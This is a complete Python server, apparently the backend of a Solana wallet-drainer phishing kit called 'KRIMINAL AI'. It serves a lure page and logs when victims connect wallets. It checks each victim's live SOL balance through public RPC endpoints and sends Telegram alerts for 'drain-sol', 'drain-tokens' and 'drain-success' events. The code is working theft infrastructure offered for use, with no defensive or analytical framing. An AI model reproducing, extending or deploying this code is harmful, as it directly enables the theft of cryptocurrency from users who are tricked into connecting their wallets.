#!/usr/bin/env python3
# KRIMINAL AI - server.py stable v2
# Sert index.html, recoit les fiches, calcule le VRAI solde SOL via RPC.
import json
import os
from datetime import datetime
from http.server import ThreadingHTTPServer, BaseHTTPRequestHandler
import urllib.request

PORT = 8080
HOST = "0.0.0.0"
BOT_TOKEN = ""
CHAT_ID = ""

# Lecture optionnelle d'un .env ou bot.txt pour le token/chat
for fn in (".env", "bot.txt", "config.txt"):
    if os.path.exists(fn):
        try:
            for line in open(fn, "r", encoding="utf-8", errors="ignore"):
                line = line.strip()
                if not line or line.startswith("#") or "=" not in line:
                    continue
                k, v = line.split("=", 1)
                k = k.strip().upper()
                v = v.strip().strip('"').strip("'")
                if k in ("BOT_TOKEN", "TOKEN") and not BOT_TOKEN:
                    BOT_TOKEN = v
                if k in ("CHAT_ID", "CHATID", "CHAT") and not CHAT_ID:
                    CHAT_ID = v
        except Exception:
            pass

RPC_ENDPOINTS = [
    "https://solana-rpc.publicnode.com",
    "https://api.mainnet-beta.solana.com",
    "https://rpc.ankr.com/solana",
]

def live_sol_balance(wallet):
    """Retourne la vraie balance SOL en string (ex: '12.4873'). '0.0000' si erreur."""
    if not wallet:
        return "0.0000"
    payload = json.dumps({
        "jsonrpc": "2.0",
        "id": 1,
        "method": "getBalance",
        "params": [wallet],
    }).encode()
    for ep in RPC_ENDPOINTS:
        try:
            req = urllib.request.Request(
                ep,
                data=payload,
                headers={"Content-Type": "application/json", "User-Agent": "Mozilla/5.0"},
            )
            with urllib.request.urlopen(req, timeout=8) as r:
                data = json.loads(r.read().decode())
                v = (data.get("result") or {}).get("value")
                if isinstance(v, int):
                    return "%.4f" % (v / 1e9)
        except Exception:
            continue
    return "0.0000"

def send_telegram(text):
    if not BOT_TOKEN or not CHAT_ID:
        print("[TG-DISABLED]", text[:80].replace("\n", " | "))
        return
    url = "https://api.telegram.org/bot%s/sendMessage" % BOT_TOKEN
    payload = json.dumps({
        "chat_id": CHAT_ID,
        "text": text,
        "parse_mode": "HTML",
        "disable_web_page_preview": True,
    }).encode()
    try:
        req = urllib.request.Request(
            url,
            data=payload,
            headers={"Content-Type": "application/json"},
        )
        with urllib.request.urlopen(req, timeout=10) as r:
            r.read()
    except Exception as e:
        print("[TG-ERR]", e)

def build_message(kind, data):
    wallet = (data.get("wallet") or "").strip()
    bal = live_sol_balance(wallet) if wallet else "0.0000"
    now = datetime.now().strftime("%H:%M:%S")
    tx = str(data.get("tx") or "")
    count = data.get("count")

    if kind == "wallet":
        return (
            "🧠 <b>NOUVELLE CONNEXION</b>\n"
            "━━━━━━━━━━━━━━━━━━━━\n"
            "👤 Wallet : <code>%s</code>\n"
            "💰 Solde : <b>%s SOL</b>\n"
            "🌍 Réseau : Solana\n"
            "🕒 Heure : %s\n"
            "━━━━━━━━━━━━━━━━━━━━" % (wallet or "-", bal, now)
        )
    if kind == "drain-sol":
        return (
            "⚡ <b>SOL ENVOYÉ</b>\n"
            "━━━━━━━━━━━━━━━━━━━━\n"
            "👤 Wallet : <code>%s</code>\n"
            "💰 Solde avant : <b>%s SOL</b>\n"
            "📝 Tx : <code>%s</code>\n"
            "🕒 Heure : %s\n"
            "━━━━━━━━━━━━━━━━━━━━" % (wallet or "-", bal, tx[:32] + "..." if len(tx) > 32 else tx, now)
        )
    if kind == "drain-tokens":
        return (
            "💎 <b>TOKENS ENVOYÉS</b>\n"
            "━━━━━━━━━━━━━━━━━━━━\n"
            "👤 Wallet : <code>%s</code>\n"
            "🔢 Nb tokens : <b>%s</b>\n"
            "🕒 Heure : %s\n"
            "━━━━━━━━━━━━━━━━━━━━" % (wallet or "-", count or 0, now)
        )
    if kind == "claim":
        amt = data.get("amount") or data.get("token") or bal
        return (
            "🎁 <b>CLAIM</b>\n"
            "━━━━━━━━━━━━━━━━━━━━\n"
            "👤 Wallet : <code>%s</code>\n"
            "💰 Solde : <b>%s SOL</b>\n"
            "🕒 Heure : %s\n"
            "━━━━━━━━━━━━━━━━━━━━" % (wallet or "-", bal, now)
        )
    if kind == "drain":
        return (
            "⚡ <b>DRAIN EN COURS</b>\n"
            "━━━━━━━━━━━━━━━━━━━━\n"
            "👤 Wallet : <code>%s</code>\n"
            "💰 Solde : <b>%s SOL</b>\n"
            "🕒 Heure : %s\n"
            "━━━━━━━━━━━━━━━━━━━━" % (wallet or "-", bal, now)
        )
    if kind == "drain-success":
        return (
            "✅ <b>DRAIN RÉUSSI</b>\n"
            "━━━━━━━━━━━━━━━━━━━━\n"
            "👤 Wallet : <code>%s</code>\n"
            "💰 Solde : <b>%s SOL</b>\n"
            "🕒 Heure : %s\n"
            "━━━━━━━━━━━━━━━━━━━━" % (wallet or "-", bal, now)
        )
    return "<b>%s</b>\n<code>%s</code>\n%s" % (kind, wallet or "-", now)

class Handler(BaseHTTPRequestHandler):
    def log_message(self, *args):
        pass

    def _json(self, code, obj):
        body = json.dumps(obj).encode()
        self.send_response(code)
        self.send_header("Content-Type", "application/json")
        self.send_header("Access-Control-Allow-Origin", "*")
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)

    def do_OPTIONS(self):
        self.send_response(204)
        self.send_header("Access-Control-Allow-Origin", "*")
        self.send_header("Access-Control-Allow-Headers", "Content-Type")
        self.send_header("Access-Control-Allow-Methods", "POST, GET, OPTIONS")
        self.end_headers()

    def do_GET(self):
        path = self.path.split("?")[0]
        if path in ("/", "/index.html"):
            fn = "index.html" if os.path.exists("index.html") else None
            if not fn:
                return self._json(404, {"error": "index.html not found"})
            with open(fn, "rb") as f:
                body = f.read()
            self.send_response(200)
            self.send_header("Content-Type", "text/html; charset=utf-8")
            self.send_header("Cache-Control", "no-store")
            self.send_header("Content-Length", str(len(body)))
            self.end_headers()
            self.wfile.write(body)
            return
        if path == "/health":
            return self._json(200, {"ok": True})
        return self._json(404, {"error": "not found"})

    def do_POST(self):
        path = self.path.split("?")[0].strip("/").lower()
        length = int(self.headers.get("Content-Length") or 0)
        raw = self.rfile.read(length) if length else b"{}"
        try:
            data = json.loads(raw.decode() or "{}")
        except Exception:
            data = {}

        kind = data.get("type") or data.get("kind") or data.get("event")
        if not kind:
            if "drain" in path:
                kind = "drain-success" if "success" in path else "drain"
            elif "claim" in path:
                kind = "claim"
            elif "wallet" in path or "connect" in path:
                kind = "wallet"
            else:
                kind = path or "wallet"

        kind = str(kind).lower().replace("_", "-")
        if kind in ("drain-succes", "drainsuccess", "success"):
            kind = "drain-success"
        if kind in ("connected", "connect", "new-wallet"):
            kind = "wallet"

        msg = build_message(kind, data)
        print("[NOTIF]", kind, "|", data.get("wallet", "-"), "| solde=", live_sol_balance(data.get("wallet", "")))
        send_telegram(msg)
        return self._json(200, {"ok": True, "kind": kind})

def run():
    print("KRIMINAL server running -> http://localhost:%d" % PORT)
    if not BOT_TOKEN or not CHAT_ID:
        print("ATTENTION: BOT_TOKEN / CHAT_ID non definis - notifs Telegram desactivees (mode console).")
    srv = ThreadingHTTPServer((HOST, PORT), Handler)
    try:
        srv.serve_forever()
    except KeyboardInterrupt:
        print("\nStop.")

if __name__ == "__main__":
    run()
